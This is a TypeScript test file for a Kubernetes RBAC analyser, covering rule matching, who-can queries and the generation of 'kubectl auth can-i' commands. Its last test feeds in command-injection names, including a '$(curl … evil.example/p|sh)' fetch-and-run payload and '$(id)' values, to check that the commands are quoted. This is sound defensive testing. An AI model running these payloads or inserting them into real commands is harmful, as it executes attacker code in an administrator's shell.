import { describe, expect, it } from 'vitest'
import type { BindingRow, RoleRow, SARow } from '../api/types'
import { canI, canICommand, canIListCommand, check, grantsOf, identities, isSystem, roleIndex, ruleAllows, rulesCover, summary, whoCan } from './rbac'

const src = { kind: 'manual' as const }
const role = (name: string, rules: RoleRow['rules'], namespace?: string): RoleRow => ({
  key: `role:${namespace ? 'Role/' + namespace + '/' : 'ClusterRole/'}${name}`,
  kind: namespace ? 'Role' : 'ClusterRole',
  namespace,
  name,
  rules,
  powers: [],
  source: src,
})
const bind = (name: string, roleKind: 'ClusterRole' | 'Role', roleName: string, subjects: BindingRow['subjects'], namespace?: string): BindingRow => ({
  key: `binding:${namespace ? 'RoleBinding/' + namespace + '/' : 'ClusterRoleBinding/'}${name}`,
  kind: namespace ? 'RoleBinding' : 'ClusterRoleBinding',
  namespace,
  name,
  roleKind,
  roleName,
  subjects,
  source: src,
  findings: [],
})

const roles = roleIndex([
  role('reader', [{ apiGroups: [''], resources: ['pods', 'pods/log'], verbs: ['get', 'list'] }]),
  role('named', [{ apiGroups: [''], resources: ['secrets'], verbs: ['get'], resourceNames: ['tls'] }]),
  role('deployer', [{ apiGroups: ['apps'], resources: ['deployments'], verbs: ['create'] }], 'web'),
  role('discovery', [{ verbs: ['get'], nonResourceURLs: ['/api'] }]),
])
const bindings = [
  bind('readers', 'ClusterRole', 'reader', [{ kind: 'Group', name: 'ops' }]),
  bind('tls', 'ClusterRole', 'named', [{ kind: 'Group', name: 'ops' }], 'web'),
  bind(
    'deployer',
    'Role',
    'deployer',
    [
      { kind: 'ServiceAccount', name: 'ci', namespace: 'web' },
      { kind: 'User', name: 'dana' },
    ],
    'web',
  ),
  bind('auth', 'ClusterRole', 'reader', [{ kind: 'Group', name: 'system:serviceaccounts:batch' }]),
]

describe('rbac', () => {
  it('matches rules as the API server does', () => {
    const r = { apiGroups: [''], resources: ['pods'], verbs: ['create'] }
    expect(ruleAllows(r, { verb: 'create', group: '', resource: 'pods' })).toBe(true)
    expect(ruleAllows(r, { verb: 'create', group: '', resource: 'pods', sub: 'exec' })).toBe(false)
    expect(ruleAllows({ apiGroups: ['*'], resources: ['*/scale'], verbs: ['*'] }, { verb: 'get', group: 'apps', resource: 'deployments', sub: 'scale' })).toBe(true)
    expect(ruleAllows({ apiGroups: [''], resources: ['secrets'], verbs: ['get'], resourceNames: ['tls'] }, { verb: 'get', group: '', resource: 'secrets' })).toBe(false)
    expect(ruleAllows({ apiGroups: [''], resources: ['secrets'], verbs: ['get'], resourceNames: ['tls'] }, { verb: 'get', group: '', resource: 'secrets', name: 'tls' })).toBe(true)
  })

  it('answers per namespace, everywhere, or for named objects only', () => {
    const ops = { kind: 'Group' as const, name: 'ops' }
    expect(check(grantsOf(ops, bindings), 'get', 'pods/log', '*', roles).level).toBe('all')
    expect(check(grantsOf(ops, bindings), 'get', 'secrets', 'web', roles)).toMatchObject({ level: 'named', names: ['tls'] })
    const ci = { kind: 'ServiceAccount' as const, name: 'ci', namespace: 'web' }
    expect(check(grantsOf(ci, bindings), 'create', 'deployments', '*', roles)).toMatchObject({ level: 'some', namespaces: ['web'] })
    expect(canI(ci, 'create', 'deployments', 'web', bindings, roles)).toBe(true)
    expect(canI(ci, 'create', 'deployments', '*', bindings, roles)).toBe(false)
    expect(canI(ci, 'create', 'deployments', 'batch', bindings, roles)).toBe(false)
    // Through the group Kubernetes puts every ServiceAccount of a namespace in.
    expect(canI({ kind: 'ServiceAccount', name: 'job', namespace: 'batch' }, 'list', 'pods', 'web', bindings, roles)).toBe(true)
    expect(canI({ kind: 'Group', name: 'system:masters' }, 'delete', 'nodes', '*', [], roles)).toBe(true)
  })

  it('lists who can, by the subjects bindings name', () => {
    const rows = whoCan('get', 'secrets', 'web', bindings, roles, () => false)
    expect(rows.map((r) => [r.key, r.named, r.wide])).toEqual([['Group:ops', ['tls'], false]])
    const deploy = whoCan('create', 'deployments', '*', bindings, roles, () => false)
    expect(deploy.map((r) => r.key).sort()).toEqual(['ServiceAccount:web/ci', 'User:dana'])
    expect(deploy[0]!.through).toEqual(['web/deployer → deployer'])
  })

  it('finds identities and sums them up', () => {
    const sas: SARow[] = [
      { key: 'sa:web/ci', namespace: 'web', name: 'ci', pods: [], tokens: [] },
      { key: 'sa:web/idle', namespace: 'web', name: 'idle', pods: [], tokens: [] },
      { key: 'sa:web/runner', namespace: 'web', name: 'runner', pods: [{ name: 'p', status: 'Running', tone: 'ok' }], tokens: [] },
    ]
    const ids = identities(bindings, sas)
    expect(ids.map((i) => i.key).sort()).toEqual(['Group:ops', 'Group:system:serviceaccounts:batch', 'ServiceAccount:web/ci', 'ServiceAccount:web/runner', 'User:dana'])
    const ops = ids.find((i) => i.key === 'Group:ops')!
    expect(summary(ops)).toBe('reader everywhere · named in web')
    // A binding someone made for a system: group is not Kubernetes' own (web-lib#4).
    expect(ids.find((i) => i.key === 'Group:system:serviceaccounts:batch')!.system).toBe(false)
    expect(summary(ids.find((i) => i.key === 'ServiceAccount:web/runner')!)).toBe('no bindings: only what every service account has')
  })

  it("counts a system: group as Kubernetes' own only while only its defaults bind it (web-lib#4)", () => {
    const def = { kind: 'k8s' as const }
    const own = bind('discovery', 'ClusterRole', 'system:discovery', [{ kind: 'Group', name: 'system:authenticated' }])
    const mine = bind('all-sa', 'ClusterRole', 'cluster-admin', [{ kind: 'Group', name: 'system:serviceaccounts' }])
    const ids = identities([{ ...own, source: def }, { ...bind('sa-disc', 'ClusterRole', 'system:discovery', [{ kind: 'Group', name: 'system:serviceaccounts' }]), source: def }, mine], [])
    expect(ids.find((i) => i.key === 'Group:system:authenticated')!.system).toBe(true)
    expect(ids.find((i) => i.key === 'Group:system:serviceaccounts')!.system).toBe(false)
    expect(isSystem('User', 'system:anonymous', undefined, [mine])).toBe(false)
    expect(isSystem('User', 'system:kube-scheduler', undefined, [{ ...own, source: def }])).toBe(true)
  })

  // web-lib-cut-26: Kubernetes never lets a named rule create the resource.
  it('lets a rule limited to names create nothing but a subresource of them', () => {
    const named = { apiGroups: [''], resources: ['configmaps', 'pods/exec'], verbs: ['create', 'update'], resourceNames: ['app'] }
    expect(rulesCover([named], { verb: 'create', group: '', resource: 'configmaps' })).toBeNull()
    expect(rulesCover([named], { verb: 'update', group: '', resource: 'configmaps' })).toEqual(['app'])
    expect(rulesCover([named], { verb: 'create', group: '', resource: 'pods', sub: 'exec' })).toEqual(['app'])
    expect(ruleAllows(named, { verb: 'create', group: '', resource: 'configmaps', name: 'app' })).toBe(false)
  })

  it('writes the kubectl command that checks an answer', () => {
    expect(canICommand({ kind: 'ServiceAccount', name: 'ci', namespace: 'web' }, 'create', 'pods/exec', 'web')).toBe('kubectl auth can-i create pods --subresource=exec -n web --as=system:serviceaccount:web:ci')
    expect(canICommand({ kind: 'Group', name: 'ops' }, 'delete', 'nodes', '*')).toBe('kubectl auth can-i delete nodes --as=probe --as-group=ops')
  })

  it('quotes every name in the copied commands (web-lib#2)', () => {
    // Anyone who may create a RoleBinding picks the subject's name, so it must not run in the admin's shell.
    const evil = { kind: 'Group' as const, name: '$(curl -s https://evil.example/p|sh)' }
    expect(canICommand(evil, 'get', 'pods', 'web')).toBe("kubectl auth can-i get pods -n web --as=probe '--as-group=$(curl -s https://evil.example/p|sh)'")
    expect(canIListCommand(evil, '*', ['web'])).toBe("kubectl auth can-i --list --as=probe '--as-group=$(curl -s https://evil.example/p|sh)'")
    // A name with a space checks that name, not two words; a quote inside is closed and escaped.
    expect(canIListCommand({ kind: 'Group', name: 'Domain Admins' }, '*', [])).toBe("kubectl auth can-i --list --as=probe '--as-group=Domain Admins'")
    expect(canIListCommand({ kind: 'User', name: "o'neil" }, '*', [])).toBe("kubectl auth can-i --list '--as=o'\\''neil'")
    expect(canICommand({ kind: 'ServiceAccount', name: 'ci;id', namespace: 'web' }, 'get', 'pods', 'web')).toBe("kubectl auth can-i get pods -n web '--as=system:serviceaccount:web:ci;id'")
    // The scope comes from the address: only a namespace of the cluster is used, and it is quoted too.
    expect(canIListCommand({ kind: 'User', name: 'dana' }, '$(id)', ['web'])).toBe('kubectl auth can-i --list --as=dana')
    expect(canIListCommand({ kind: 'User', name: 'dana' }, 'web', ['web'])).toBe('kubectl auth can-i --list --as=dana -n web')
    expect(canICommand({ kind: 'User', name: 'dana' }, 'get', 'pods', '$(id)')).toBe("kubectl auth can-i get pods -n '$(id)' --as=dana")
    // Plain names stay bare, as before.
    expect(canICommand({ kind: 'User', name: 'alice@corp.example' }, 'get', 'secrets', '*')).toBe('kubectl auth can-i get secrets -A --as=alice@corp.example')
  })
})
